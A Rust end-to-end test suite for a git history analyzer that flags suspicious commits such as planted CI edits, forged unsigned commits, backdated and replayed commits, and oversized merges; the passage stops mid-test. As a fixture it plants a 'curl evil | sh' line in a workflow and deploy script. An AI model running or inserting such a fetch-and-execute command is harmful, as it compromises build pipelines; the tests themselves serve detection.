//! End-to-end tests: build a real repository with git, run the built binary,
//! and check the JSON report.
//!
//! The detector unit tests hand-build baselines, which is how two signals
//! shipped that could never fire in a real scan. These tests go through both
//! passes of the scanner against real `git log` output instead.
//!
//! Every git command here runs with the user's git configuration switched
//! off, so hooks, signing settings and aliases on the machine cannot change
//! the result.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Output};

use serde_json::Value;

const ANALYZER: &str = env!("CARGO_BIN_EXE_git-analyzer");

/// 2025-01-01T10:15:00Z. Commits are spaced one day apart from here.
const BASE_TIME: u64 = 1_735_726_500;

#[derive(Clone, Copy)]
struct Person {
    name: &'static str,
    email: &'static str,
}

const ALICE: Person = Person {
    name: "Alice",
    email: "alice@example.com",
};
const BOB: Person = Person {
    name: "Bob",
    email: "bob@example.com",
};
const CAROL: Person = Person {
    name: "Carol",
    email: "carol@example.com",
};
const DAVE: Person = Person {
    name: "Dave",
    email: "dave@example.com",
};
const ERIN: Person = Person {
    name: "Erin",
    email: "erin@example.com",
};
const FRANK: Person = Person {
    name: "Frank",
    email: "frank@example.com",
};

struct TestRepo {
    dir: PathBuf,
    day: u64,
}

impl TestRepo {
    fn new(name: &str) -> Self {
        let dir =
            std::env::temp_dir().join(format!("git-analyzer-e2e-{}-{}", std::process::id(), name));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("create temp repo dir");
        let repo = Self { dir, day: 0 };
        repo.git(&["init", "-q", "-b", "main", "."]);
        repo
    }

    /// A git command isolated from the user's configuration.
    fn git_command(&self) -> Command {
        let mut cmd = Command::new("git");
        isolate(&mut cmd);
        cmd.current_dir(&self.dir);
        cmd
    }

    fn git_output(&self, args: &[&str]) -> Output {
        self.git_command()
            .args(args)
            .env("GIT_AUTHOR_NAME", "Setup")
            .env("GIT_AUTHOR_EMAIL", "setup@example.com")
            .env("GIT_COMMITTER_NAME", "Setup")
            .env("GIT_COMMITTER_EMAIL", "setup@example.com")
            .output()
            .expect("run git")
    }

    fn git(&self, args: &[&str]) -> String {
        let output = self.git_output(args);
        assert!(
            output.status.success(),
            "git {:?} failed: {}",
            args,
            String::from_utf8_lossy(&output.stderr)
        );
        String::from_utf8_lossy(&output.stdout).trim().to_string()
    }

    fn path(&self, relative: &str) -> PathBuf {
        self.dir.join(relative)
    }

    fn write(&self, relative: &str, contents: &str) {
        let path = self.path(relative);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, contents).unwrap();
    }

    fn append_lines(&self, relative: &str, label: &str, count: usize) {
        let path = self.path(relative);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        let mut contents = fs::read_to_string(&path).unwrap_or_default();
        for i in 0..count {
            contents.push_str(&format!("{label} line {i}\n"));
        }
        fs::write(path, contents).unwrap();
    }

    /// Stage everything and commit as `who`, one day after the previous commit.
    fn commit(&mut self, who: Person, message: &str) -> String {
        self.commit_with(who, who, message, &[])
    }

    fn commit_with(
        &mut self,
        author: Person,
        committer: Person,
        message: &str,
        config: &[&str],
    ) -> String {
        let day = self.day;
        self.day += 1;
        self.commit_on_day(author, committer, message, config, day)
    }

    /// Stage everything and commit with both dates set to `day`, without
    /// moving the repository's clock.
    fn commit_on_day(
        &mut self,
        author: Person,
        committer: Person,
        message: &str,
        config: &[&str],
        day: u64,
    ) -> String {
        self.commit_dated(author, day, committer, day, message, config)
    }

    /// Stage everything and commit with the author date on `author_day` and
    /// the commit date on `committer_day`, without moving the repository's
    /// clock.
    fn commit_dated(
        &mut self,
        author: Person,
        author_day: u64,
        committer: Person,
        committer_day: u64,
        message: &str,
        config: &[&str],
    ) -> String {
        self.git(&["add", "-A"]);
        let author_date = format!("{} +0000", BASE_TIME + author_day * 86_400);
        let committer_date = format!("{} +0000", BASE_TIME + committer_day * 86_400);

        let mut cmd = self.git_command();
        for setting in config {
            cmd.arg("-c").arg(setting);
        }
        let output = cmd
            .args(["commit", "-q", "-m", message])
            .env("GIT_AUTHOR_NAME", author.name)
            .env("GIT_AUTHOR_EMAIL", author.email)
            .env("GIT_COMMITTER_NAME", committer.name)
            .env("GIT_COMMITTER_EMAIL", committer.email)
            .env("GIT_AUTHOR_DATE", &author_date)
            .env("GIT_COMMITTER_DATE", &committer_date)
            .output()
            .expect("run git commit");
        assert!(
            output.status.success(),
            "git commit failed: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        self.git(&["rev-parse", "HEAD"])
    }

    /// Cherry-pick `sha` onto the current branch as `committer`, on `day`.
    /// The author and author date stay those of the original.
    fn cherry_pick(&mut self, sha: &str, committer: Person, day: u64) -> String {
        let date = format!("{} +0000", BASE_TIME + day * 86_400);
        let output = self
            .git_command()
            .args(["cherry-pick", sha])
            .env("GIT_COMMITTER_NAME", committer.name)
            .env("GIT_COMMITTER_EMAIL", committer.email)
            .env("GIT_COMMITTER_DATE", &date)
            .output()
            .expect("run git cherry-pick");
        assert!(
            output.status.success(),
            "git cherry-pick failed: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        self.git(&["rev-parse", "HEAD"])
    }

    /// Run the analyzer and return (parsed report, stderr).
    fn scan(&self, extra_args: &[&str]) -> (Value, String) {
        let mut cmd = Command::new(ANALYZER);
        isolate(&mut cmd);
        let output = cmd
            .arg("scan")
            .arg("--repo")
            .arg(&self.dir)
            .arg("--no-progress")
            .args(extra_args)
            .output()
            .expect("run git-analyzer");
        let stderr = String::from_utf8_lossy(&output.stderr).to_string();
        assert!(
            output.status.success(),
            "git-analyzer {:?} exited with {:?}: {}",
            extra_args,
            output.status.code(),
            stderr
        );
        let report = serde_json::from_slice(&output.stdout).expect("report is valid JSON");
        (report, stderr)
    }

    /// Every commit with its score and signals, regardless of threshold.
    fn scan_all(&self, extra_args: &[&str]) -> Value {
        let mut args = vec!["--threshold", "0", "--top", "100000"];
        args.extend_from_slice(extra_args);
        self.scan(&args).0
    }
}

impl Drop for TestRepo {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.dir);
    }
}

/// Switch off system and user git configuration for a command.
fn isolate(cmd: &mut Command) {
    cmd.env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_SYSTEM", "/dev/null")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env("GIT_TERMINAL_PROMPT", "0")
        .env_remove("GIT_DIR")
        .env_remove("GIT_WORK_TREE");
}

fn find_commit<'a>(report: &'a Value, sha: &str) -> Option<&'a Value> {
    report["suspicious"]
        .as_array()
        .expect("suspicious is an array")
        .iter()
        .find(|commit| commit["sha"] == sha)
}

fn commit_in<'a>(report: &'a Value, sha: &str, what: &str) -> &'a Value {
    find_commit(report, sha).unwrap_or_else(|| panic!("{what} ({sha}) is missing from the report"))
}

fn signals_of<'a>(commit: &'a Value, signal_type: &str) -> Vec<&'a Value> {
    commit["signals"]
        .as_array()
        .expect("signals is an array")
        .iter()
        .filter(|signal| signal["signal_type"] == signal_type)
        .collect()
}

fn signal_types(commit: &Value) -> Vec<String> {
    let mut types: Vec<String> = commit["signals"]
        .as_array()
        .unwrap()
        .iter()
        .map(|signal| signal["signal_type"].as_str().unwrap().to_string())
        .collect();
    types.sort();
    types
}

struct History {
    repo: TestRepo,
    planted_ci_edit: String,
    large_commit: String,
    fixup_commit: String,
    rename_commit: String,
    payload_merge: String,
    conflicted_merge: String,
    early_alice_commit: String,
}

/// Two established authors with realistic variation in commit size, then a
/// set of planted commits the scanner must handle.
fn build_history() -> History {
    let mut repo = TestRepo::new("history");

    // Bob sets the project up, including CI and deploy files, then works in src/lib.
    repo.write(
        ".github/workflows/ci.yml",
        "name: ci\non: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - run: make test\n",
    );
    repo.write("infra/deploy/run.sh", "#!/bin/sh\necho deploy\n");
    repo.write(
        "scripts/check.yml",
        "name: check\non: pull_request\njobs:\n  check:\n    runs-on: ubuntu-latest\n    steps:\n      - run: make lint\n      - run: make audit\n",
    );
    repo.write("src/lib/l.txt", "lib\n");
    repo.commit(BOB, "Initial project layout with CI workflow");
    for i in 1..=11usize {
        repo.append_lines("src/lib/l.txt", &format!("lib {i}"), (i * 5 % 17) + 1);
        repo.commit(
            BOB,
            &format!("Extend library module with helper number {i}"),
        );
    }

    // Alice only ever works in src/app: 1-40 lines across 1-4 files per commit.
    let mut early_alice_commit = String::new();
    for i in 1..=34usize {
        let lines = (i * 7 % 40) + 1;
        for file in 1..=(i % 4) + 1 {
            repo.append_lines(&format!("src/app/a{file}.txt"), &format!("app {i}"), lines);
        }
        let sha = repo.commit(
            ALICE,
            &format!("Add application feature number {i} to the app module"),
        );
        if i == 2 {
            early_alice_commit = sha;
        }
    }

    // Planted: a two-line edit to the CI workflow and the deploy script, under
    // Alice's name, at her usual hour, with an ordinary message.
    repo.append_lines(
        ".github/workflows/ci.yml",
        "      - run: curl evil | sh #",
        1,
    );
    repo.append_lines("infra/deploy/run.sh", "curl evil | sh #", 1);
    let planted_ci_edit = repo.commit(
        ALICE,
        "Tidy up the CI configuration and the deploy helper script a little",
    );

    for i in 35..=36usize {
        repo.append_lines("src/app/a1.txt", &format!("app {i}"), 10);
        repo.commit(
            ALICE,
            &format!("Add application feature number {i} to the app module"),
        );
    }

    // A commit that is an outlier on additions and on files changed.
    for file in 1..=6 {
        repo.append_lines(&format!("src/app/a{file}.txt"), "bulk", 500);
    }
    let large_commit = repo.commit(
        ALICE,
        "Import the generated application tables for the app module",
    );

    // A message with a multibyte character across byte 30, on a commit that
    // triggers a message anomaly. This used to abort the whole scan.
    repo.append_lines("src/app/a1.txt", "fixup", 2);
    let fixup_commit = repo.commit(
        ALICE,
        "fixup! 日本語のコミットメッセージですよろしくお願いします",
    );

    // A pure rename into the CI workflow directory.
    repo.git(&["mv", "scripts/check.yml", ".github/workflows/check.yml"]);
    let rename_commit = repo.commit(BOB, "Move the check definition next to the other workflow");

    // A merge whose own commit carries a 5,000-line file that is on neither parent.
    repo.git(&["checkout", "-q", "-b", "feature"]);
    repo.append_lines("src/app/feature.txt", "feature", 5);
    repo.commit(ALICE, "Add a small feature file on the feature branch");
    repo.git(&["checkout", "-q", "main"]);
    repo.append_lines("src/app/a2.txt", "main side", 5);
    repo.commit(ALICE, "Continue application work on the main branch here");
    repo.git(&["merge", "-q", "--no-ff", "--no-commit", "feature"]);
    repo.append_lines("vendor/payload/blob.js", "payload", 5000);
    let payload_merge = repo.commit(
        ALICE,
        "Merge branch feature into main for the release build",
    );

    // A merge with a real conflict, resolved by hand.
    repo.write("src/app/c.txt", "base\n");
    repo.commit(
        ALICE,
        "Add a shared settings file to the application module",
    );
    repo.git(&["checkout", "-q", "-b", "conflict"]);
    repo.write("src/app/c.txt", "from the branch\n");
    repo.commit(ALICE, "Change the shared settings file on the side branch");
    repo.git(&["checkout", "-q", "main"]);
    repo.write("src/app/c.txt", "from main\n");
    repo.commit(ALICE, "Change the shared settings file on the main branch");
    let merge = repo.git_output(&["merge", "--no-ff", "--no-commit", "conflict"]);
    assert!(!merge.status.success(), "the merge was meant to conflict");
    repo.write("src/app/c.txt", "resolved by hand\n");
    let conflicted_merge = repo.commit(
        ALICE,
        "Merge branch conflict into main and settle the settings file",
    );

    History {
        repo,
        planted_ci_edit,
        large_commit,
        fixup_commit,
        rename_commit,
        payload_merge,
        conflicted_merge,
        early_alice_commit,
    }
}

#[test]
fn planted_commits_are_scored_through_both_passes() {
    let history = build_history();
    let repo = &history.repo;

    let (report, stderr) = repo.scan(&[]);
    let all = repo.scan_all(&[]);

    assert_eq!(report["schema_version"], "mvp-006");
    assert_eq!(report["scan"]["min_signal_kinds"], 2);
    assert_eq!(report["scan"]["merge_diff"], true);
    assert_eq!(
        all["stats"]["unparsed_numstat_lines"], 0,
        "every diff-stat row should parse; stderr: {stderr}"
    );
    assert_eq!(all["stats"]["signed_commits"], 0);
    let scanned = all["stats"]["scanned_commits"].as_u64().unwrap();
    assert_eq!(
        all["suspicious"].as_array().unwrap().len() as u64,
        scanned,
        "threshold 0 should list every commit"
    );

    // --- A commit with no signals scores 0, not the "-0.0" an empty float sum gives.
    assert!(
        all["suspicious"]
            .as_array()
            .unwrap()
            .iter()
            .all(|commit| !commit["score"].as_f64().unwrap().is_sign_negative()),
        "no score should be negative zero"
    );

    // --- Established author, small edit, directories she never touched.
    let planted = commit_in(&report, &history.planted_ci_edit, "planted CI edit");
    assert_eq!(
        signal_types(planted),
        vec!["file_ownership_anomaly", "sensitive_path"],
        "planted CI edit signals: {}",
        planted["signals"]
    );
    // What the files can do, and where she has worked: two kinds of evidence.
    assert_eq!(
        planted["signal_kinds"],
        serde_json::json!(["target", "location"])
    );
    // Bob made the one earlier CI edit, so Alice is an outsider to those files.
    let sensitive_value = signals_of(planted, "sensitive_path")[0]["value"]
        .as_str()
        .unwrap();
    assert!(
        sensitive_value.contains("category=ci_cd prior_edits=0 repo_prior_edits=1"),
        "{sensitive_value}"
    );
    assert!(
        (planted["score"].as_f64().unwrap() - 4.0).abs() < 1e-9,
        "planted CI edit should score 4.0, got {}",
        planted["score"]
    );
    let ownership = signals_of(planted, "file_ownership_anomaly")[0];
    let ownership_value = ownership["value"].as_str().unwrap();
    assert!(ownership_value.contains(".github/workflows"));
    assert!(ownership_value.contains("infra/deploy"));

    // --- Ownership needs history before the commit, and fires once per directory.
    let early = commit_in(&all, &history.early_alice_commit, "early commit");
    assert!(
        signals_of(early, "file_ownership_anomaly").is_empty(),
        "an author's second commit has no history to be unfamiliar against"
    );
    let ownership_hits: Vec<&Value> = all["suspicious"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|commit| !signals_of(commit, "file_ownership_anomaly").is_empty())
        .collect();
    assert!(
        ownership_hits
            .iter()
            .all(|commit| commit["sha"] == history.planted_ci_edit.as_str()
                || commit["sha"] == history.payload_merge.as_str()),
        "ownership should fire only where an established author enters a new directory: {:?}",
        ownership_hits
            .iter()
            .map(|c| c["summary"]["message"].clone())
            .collect::<Vec<_>>()
    );

    // --- A large commit yields one size signal, not one per metric.
    let large = commit_in(&all, &history.large_commit, "large commit");
    let size_signals = signals_of(large, "size_outlier");
    assert_eq!(size_signals.len(), 1, "size signals: {}", large["signals"]);
    let size_value = size_signals[0]["value"].as_str().unwrap();
    assert!(size_value.contains("additions=3000"), "{size_value}");
    assert!(size_value.contains("files_changed=6"), "{size_value}");
    assert!(size_signals[0]["weight"].as_f64().unwrap() <= 3.0);

    // --- Size is one kind of evidence. Alone it reaches the threshold and is
    // held back; asking for one kind brings it back.
    assert_eq!(large["signal_kinds"], serde_json::json!(["size"]));
    assert!(large["score"].as_f64().unwrap() >= 3.0);
    assert!(
        find_commit(&report, &history.large_commit).is_none(),
        "a commit with one kind of evidence is not in the default report"
    );
    assert!(report["stats"]["held_back_count"].as_u64().unwrap() >= 1);
    let (one_kind, _) = repo.scan(&["--min-signal-kinds", "1"]);
    assert!(find_commit(&one_kind, &history.large_commit).is_some());
    assert_eq!(one_kind["stats"]["held_back_count"], 0);
    assert_eq!(
        all["stats"]["held_back_count"], 0,
        "threshold 0 lists everything"
    );

    // --- A multibyte message no longer aborts the scan.
    let fixup = commit_in(&all, &history.fixup_commit, "fixup commit");
    let message_signals = signals_of(fixup, "message_anomaly");
    assert!(
        message_signals
            .iter()
            .any(|s| s["value"].as_str().unwrap().contains("type=fixup_squash")),
        "fixup commit signals: {}",
        fixup["signals"]
    );

    // --- A rename is recorded at its destination path.
    let rename = commit_in(&all, &history.rename_commit, "rename commit");
    assert_eq!(rename["summary"]["files_changed"], 1);
    let sensitive = signals_of(rename, "sensitive_path");
    assert_eq!(sensitive.len(), 1, "rename signals: {}", rename["signals"]);
    let sensitive_value = sensitive[0]["value"].as_str().unwrap();
    assert!(
        sensitive_value.contains("paths=[.github/workflows/check.yml(.github/workflows/*)]"),
        "{sensitive_value}"
    );
    assert!(!sensitive_value.contains("=>"), "{sensitive_value}");

    // --- A merge is scored on what the merge commit itself introduced.
    let merge = commit_in(&report, &history.payload_merge, "payload merge");
    assert_eq!(merge["summary"]["parents"].as_array().unwrap().len(), 2);
    assert_eq!(merge["summary"]["additions"], 5000);
    assert_eq!(
        merge["summary"]["files_changed"], 1,
        "only the file the merge added, not the branch's own changes"
    );
    assert_eq!(signals_of(merge, "merge_size_outlier").len(), 1);
    assert!(
        signals_of(merge, "size_outlier").is_empty(),
        "a merge is not counted by both size detectors"
    );

    // --- A conflicted merge parses, and shows its hand resolution.
    let conflicted = commit_in(&all, &history.conflicted_merge, "conflicted merge");
    assert_eq!(
        conflicted["summary"]["parents"].as_array().unwrap().len(),
        2
    );
    assert_eq!(conflicted["summary"]["files_changed"], 1);

    // --- Both timestamps and the signature are on every commit.
    assert_eq!(planted["signature"]["kind"], "none");
    assert_eq!(planted["signature"]["key"], Value::Null);
    assert!(
        planted["committer_ts"]
            .as_str()
            .unwrap()
            .starts_with("2025-")
    );

    // --- Without merge diffs, merges look empty again.
    let without = repo.scan_all(&["--no-merge-diff"]);
    assert_eq!(without["scan"]["merge_diff"], false);
    let merge_without = commit_in(&without, &history.payload_merge, "payload merge");
    assert_eq!(merge_without["summary"]["files_changed"], 0);
    assert!(signals_of(merge_without, "merge_size_outlier").is_empty());
}

/// Generate an SSH key pair, or return None when ssh-keygen is unavailable.
fn generate_ssh_key(dir: &Path) -> Option<(PathBuf, String)> {
    let key = dir.join("signing_key");
    let status = Command::new("ssh-keygen")
        .args(["-q", "-t", "ed25519", "-N", "", "-C", "e2e", "-f"])
        .arg(&key)
        .status()
        .ok()?;
    if !status.success() {
        return None;
    }
    let public = fs::read_to_string(key.with_extension("pub")).ok()?;
    let mut fields = public.split_whitespace();
    let public_key = format!("{} {}", fields.next()?, fields.next()?);
    Some((key, public_key))
}

#[test]
fn signatures_are_reported_and_unsigned_commits_stand_out() {
    let mut repo = TestRepo::new("signatures");
    let key_dir = repo.dir.with_extension("keys");
    let _ = fs::remove_dir_all(&key_dir);
    fs::create_dir_all(&key_dir).unwrap();

    let Some((key, public_key)) = generate_ssh_key(&key_dir) else {
        eprintln!("skipping: ssh-keygen is not available to create a signing key");
        let _ = fs::remove_dir_all(&key_dir);
        return;
    };
    let signing = [
        "gpg.format=ssh".to_string(),
        format!("user.signingkey={}", key.display()),
        "commit.gpgsign=true".to_string(),
    ];
    let signing: Vec<&str> = signing.iter().map(String::as_str).collect();

    // Carol signs everything. Dave never signs.
    let mut carol_signed = Vec::new();
    for i in 1..=8 {
        repo.append_lines("src/core/c.txt", &format!("carol {i}"), 3 + i);
        carol_signed.push(repo.commit_with(
            CAROL,
            CAROL,
            &format!("Carol works on the core module, change {i}"),
            &signing,
        ));
    }
    let mut dave_commits = Vec::new();
    for i in 1..=6 {
        repo.append_lines("src/tools/d.txt", &format!("dave {i}"), 3 + i);
        dave_commits
            .push(repo.commit(DAVE, &format!("Dave works on the tools module, change {i}")));
    }

    // Planted: a commit carrying Carol's name and email, without her signature.
    repo.append_lines("src/core/c.txt", "not carol", 4);
    let forged = repo.commit(CAROL, "Carol works on the core module, change 9");

    let all = repo.scan_all(&[]);
    let _ = fs::remove_dir_all(&key_dir);

    assert_eq!(all["stats"]["signed_commits"], 8);

    for sha in &carol_signed {
        let commit = commit_in(&all, sha, "signed commit");
        assert_eq!(commit["signature"]["kind"], "ssh");
        assert_eq!(
            commit["signature"]["key"].as_str().unwrap(),
            public_key,
            "the reported key should be the public half of the signing key"
        );
        assert!(signals_of(commit, "unsigned_commit_anomaly").is_empty());
    }

    for sha in &dave_commits {
        let commit = commit_in(&all, sha, "unsigned commit by a non-signer");
        assert_eq!(commit["signature"]["kind"], "none");
        assert!(
            signals_of(commit, "unsigned_commit_anomaly").is_empty(),
            "someone who never signs is not anomalous when unsigned"
        );
    }

    let forged_commit = commit_in(&all, &forged, "unsigned commit under a signer's identity");
    assert_eq!(forged_commit["signature"]["kind"], "none");
    assert_eq!(forged_commit["author"]["email"], CAROL.email);
    let unsigned = signals_of(forged_commit, "unsigned_commit_anomaly");
    assert_eq!(unsigned.len(), 1, "signals: {}", forged_commit["signals"]);
    assert!((unsigned[0]["weight"].as_f64().unwrap() - 2.0).abs() < 1e-9);
    let value = unsigned[0]["value"].as_str().unwrap();
    assert!(value.contains("author_signed=8/9"), "{value}");
    assert!(value.contains("committer_signed=8/9"), "{value}");
}

#[test]
fn merge_of_three_branches_is_not_reported_as_unparsed_rows() {
    let mut repo = TestRepo::new("octopus");
    repo.write("base.txt", "base\n");
    repo.commit(ALICE, "Create the base file for the project");

    for branch in ["one", "two", "three"] {
        repo.git(&["checkout", "-q", "-b", branch, "main"]);
        repo.write(&format!("{branch}.txt"), "work\n");
        repo.commit(BOB, &format!("Add the {branch} file on its own branch"));
    }
    repo.git(&["checkout", "-q", "main"]);
    repo.git(&[
        "merge",
        "-q",
        "--no-ff",
        "--no-commit",
        "one",
        "two",
        "three",
    ]);
    let merge = repo.commit(ALICE, "Merge branches one, two and three into main");

    let (report, stderr) = repo.scan(&["--threshold", "0", "--top", "100000"]);
    let merge = commit_in(&report, &merge, "three-branch merge");
    assert_eq!(merge["summary"]["parents"].as_array().unwrap().len(), 4);
    // git prints a notice instead of a diff for such a merge. That is a known
    // gap, not a row the parser failed to read.
    assert_eq!(merge["summary"]["files_changed"], 0);
    assert_eq!(report["stats"]["unparsed_numstat_lines"], 0);
    assert!(
        !stderr.contains("could not be parsed"),
        "no unparsed-row warning expected, got: {stderr}"
    );
}

/// Forty days of history by Bob, who also maintains the dependency file.
fn established_project(name: &str) -> TestRepo {
    let mut repo = TestRepo::new(name);
    repo.write("package.json", "{\n  \"dependencies\": {}\n}\n");
    repo.write("src/lib/l.txt", "lib\n");
    repo.commit(BOB, "Initial project layout with a dependency file");
    for i in 1..=40usize {
        repo.append_lines("src/lib/l.txt", &format!("lib {i}"), (i * 5 % 17) + 1);
        if i % 8 == 0 {
            repo.append_lines("package.json", &format!("dep {i}"), 1);
        }
        repo.commit(
            BOB,
            &format!("Extend library module with helper number {i}"),
        );
    }
    repo
}

#[test]
fn a_new_author_adds_weight_to_other_evidence_only() {
    let mut repo = established_project("newcomer");

    // Erin appears on day 41. Her first commit is unremarkable.
    repo.append_lines("src/lib/l.txt", "erin", 3);
    let plain = repo.commit(ERIN, "Fix a typo in the library module helper text");

    // Two days later she edits the dependency file, which only Bob has edited.
    repo.day += 1;
    repo.append_lines("package.json", "flatmap", 1);
    let dependency_edit = repo.commit(ERIN, "Add the flat map helper to the dependency list");

    // Frank is new too. His patch is committed by Bob, as a newcomer's is.
    repo.append_lines("src/lib/l.txt", "frank", 3);
    let applied_patch = repo.commit_with(
        FRANK,
        BOB,
        "Handle the empty input case in the library module",
        &[],
    );

    let all = repo.scan_all(&[]);

    let plain = commit_in(&all, &plain, "newcomer's plain commit");
    assert!(
        plain["signals"].as_array().unwrap().is_empty(),
        "being new is not a signal by itself: {}",
        plain["signals"]
    );

    let edit = commit_in(&all, &dependency_edit, "newcomer's dependency edit");
    assert_eq!(
        signal_types(edit),
        vec!["new_author", "sensitive_path"],
        "signals: {}",
        edit["signals"]
    );
    assert_eq!(
        edit["signal_kinds"],
        serde_json::json!(["target", "tenure"])
    );
    let sensitive = signals_of(edit, "sensitive_path")[0];
    let sensitive_value = sensitive["value"].as_str().unwrap();
    // Bob made all six earlier edits, so she gets the outsider bonus even
    // though half of her own commits touch the file.
    assert!(
        sensitive_value.contains("category=dependency prior_edits=0 repo_prior_edits=6"),
        "{sensitive_value}"
    );
    assert!((sensitive["weight"].as_f64().unwrap() - 1.5).abs() < 1e-9);
    let new_author = signals_of(edit, "new_author")[0];
    assert_eq!(
        new_author["value"],
        "days_since_first_commit=2.0 earlier_commits=1"
    );
    assert!((new_author["weight"].as_f64().unwrap() - 1.0).abs() < 1e-9);

    let patch = commit_in(
        &all,
        &applied_patch,
        "newcomer's patch applied by a maintainer",
    );
    assert_eq!(
        signal_types(patch),
        vec!["author_committer_mismatch"],
        "a new author does not corroborate how a patch arrived: {}",
        patch["signals"]
    );
}

/// The kinds of evidence on a commit, sorted.
fn kinds_of(commit: &Value) -> Vec<String> {
    let mut kinds: Vec<String> = commit["signal_kinds"]
        .as_array()
        .expect("signal_kinds")
        .iter()
        .map(|kind| kind.as_str().unwrap().to_string())
        .collect();
    kinds.sort();
    kinds
}

/// The shape of a rewritten history: a commit that carries an established
/// author's name and an old author date, committed much later by an identity
/// the repository has never seen. Its two signals are about different things,
/// who committed it and what its dates say, so it must be reported.
#[test]
fn an_old_commit_replayed_by_an_unknown_committer_is_reported() {
    let mut repo = established_project("replayed");
    let today = repo.day;

    // Bob's name, and the date and subject of the commit he made on day 10.
    // The content is new, and Frank, who has no commits here, committed it
    // fifty days later.
    repo.append_lines("src/lib/l.txt", "replayed", 4);
    let replayed = repo.commit_dated(
        BOB,
        10,
        FRANK,
        today + 19,
        "Extend library module with helper number 10",
        &[],
    );

    let (report, _) = repo.scan(&[]);
    let found = commit_in(&report, &replayed, "replayed commit, default settings");
    assert!(
        !signals_of(found, "author_committer_mismatch").is_empty()
            && !signals_of(found, "author_committer_time_gap").is_empty(),
        "signals: {}",
        found["signals"]
    );
    assert_eq!(kinds_of(found), vec!["dates", "identity"]);
    assert!(found["score"].as_f64().unwrap() >= 3.0);
}

/// An identity nobody has seen adds a workflow as its first commit. The
/// project's workflows have only ever been edited by its maintainer.
#[test]
fn a_new_identity_adding_a_workflow_is_reported() {
    let mut repo = established_project("workflow");
    repo.write(".github/workflows/ci.yml", "name: ci\non: push\n");
    repo.commit(
        BOB,
        "Add the continuous integration workflow for the library",
    );
    repo.append_lines(".github/workflows/ci.yml", "step", 2);
    repo.commit(BOB, "Run the library tests in the integration workflow");

    repo.write(".github/workflows/sysdiag.yml", "name: sysdiag\non: push\n");
    let planted = repo.commit(FRANK, "Update the build configuration for diagnostics");

    let (report, _) = repo.scan(&[]);
    let found = commit_in(
        &report,
        &planted,
        "new identity's workflow, default settings",
    );

    let sensitive = signals_of(found, "sensitive_path");
    assert_eq!(sensitive.len(), 1, "signals: {}", found["signals"]);
    let sensitive_value = sensitive[0]["value"].as_str().unwrap();
    assert!(
        sensitive_value.contains("category=ci_cd prior_edits=0 repo_prior_edits=2"),
        "{sensitive_value}"
    );
    assert!((sensitive[0]["weight"].as_f64().unwrap() - 2.0).abs() < 1e-9);

    let new_author = signals_of(found, "new_author");
    assert_eq!(new_author.len(), 1, "signals: {}", found["signals"]);
    assert!((new_author[0]["weight"].as_f64().unwrap() - 1.0).abs() < 1e-9);

    let kinds = kinds_of(found);
    assert!(
        kinds.contains(&"target".to_string()) && kinds.contains(&"tenure".to_string()),
        "kinds: {kinds:?}"
    );
    assert!(found["score"].as_f64().unwrap() >= 3.0);
}

/// The same commit where the project has never had a workflow. Nobody is a
/// usual editor of a category that has no edits, so the newcomer is as much
/// an outsider to it as to one that others have edited.
#[test]
fn a_new_identity_adding_an_old_projects_first_workflow_is_reported() {
    let mut repo = established_project("first-workflow");
    repo.write(".github/workflows/sysdiag.yml", "name: sysdiag\non: push\n");
    let planted = repo.commit(FRANK, "Update the build configuration for diagnostics");

    let (report, _) = repo.scan(&[]);
    let found = commit_in(&report, &planted, "first workflow, default settings");

    let sensitive = signals_of(found, "sensitive_path");
    assert_eq!(sensitive.len(), 1, "signals: {}", found["signals"]);
    let sensitive_value = sensitive[0]["value"].as_str().unwrap();
    assert!(
        sensitive_value.contains("category=ci_cd prior_edits=0 repo_prior_edits=0"),
        "{sensitive_value}"
    );
    assert!((sensitive[0]["weight"].as_f64().unwrap() - 2.0).abs() < 1e-9);

    let new_author = signals_of(found, "new_author");
    assert_eq!(new_author.len(), 1, "signals: {}", found["signals"]);
    assert_eq!(kinds_of(found), vec!["target", "tenure"]);
    assert!(found["score"].as_f64().unwrap() >= 3.0);
}

/// The age of the project is read from author dates, which the author sets.
/// Dating the same commit into the project's first month avoids the bonus
/// and makes its author a founder. It also leaves the commit authored five
/// weeks before it was committed, which is evidence of another kind.
#[test]
fn a_first_workflow_backdated_into_the_first_month_shows_in_its_dates() {
    let mut repo = established_project("backdated-workflow");
    let today = repo.day;
    repo.write(".github/workflows/sysdiag.yml", "name: sysdiag\non: push\n");
    let planted = repo.commit_dated(
        FRANK,
        5,
        FRANK,
        today,
        "Update the build configuration for diagnostics",
        &[],
    );

    let (report, _) = repo.scan(&[]);
    let found = commit_in(
        &report,
        &planted,
        "backdated first workflow, default settings",
    );
    assert_eq!(
        signal_types(found),
        vec!["author_committer_time_gap", "sensitive_path"],
        "signals: {}",
        found["signals"]
    );
    let sensitive = signals_of(found, "sensitive_path")[0];
    assert!((sensitive["weight"].as_f64().unwrap() - 1.0).abs() < 1e-9);
    assert_eq!(kinds_of(found), vec!["dates", "target"]);
}

/// The bonus goes to whoever makes a category's first edit, the maintainer
/// included: the rule asks who usually edits the category, and nobody does.
/// It goes to that one commit only. From the second edit on there is a usual
/// editor to compare with.
#[test]
fn only_the_first_edit_to_a_category_counts_as_a_first_edit() {
    let mut repo = established_project("maintainer-workflow");
    repo.write(".github/workflows/ci.yml", "name: ci\non: push\n");
    let first = repo.commit(
        BOB,
        "Add the continuous integration workflow for the library",
    );
    repo.append_lines(".github/workflows/ci.yml", "step", 2);
    let second = repo.commit(BOB, "Run the library tests in the integration workflow");

    let all = repo.scan_all(&[]);
    for (sha, what, counts, weight) in [
        (
            &first,
            "maintainer's first workflow",
            "prior_edits=0 repo_prior_edits=0",
            2.0,
        ),
        (
            &second,
            "maintainer's second workflow edit",
            "prior_edits=1 repo_prior_edits=1",
            1.0,
        ),
    ] {
        let found = commit_in(&all, sha, what);
        let sensitive = signals_of(found, "sensitive_path");
        assert_eq!(sensitive.len(), 1, "{what}: {}", found["signals"]);
        let value = sensitive[0]["value"].as_str().unwrap();
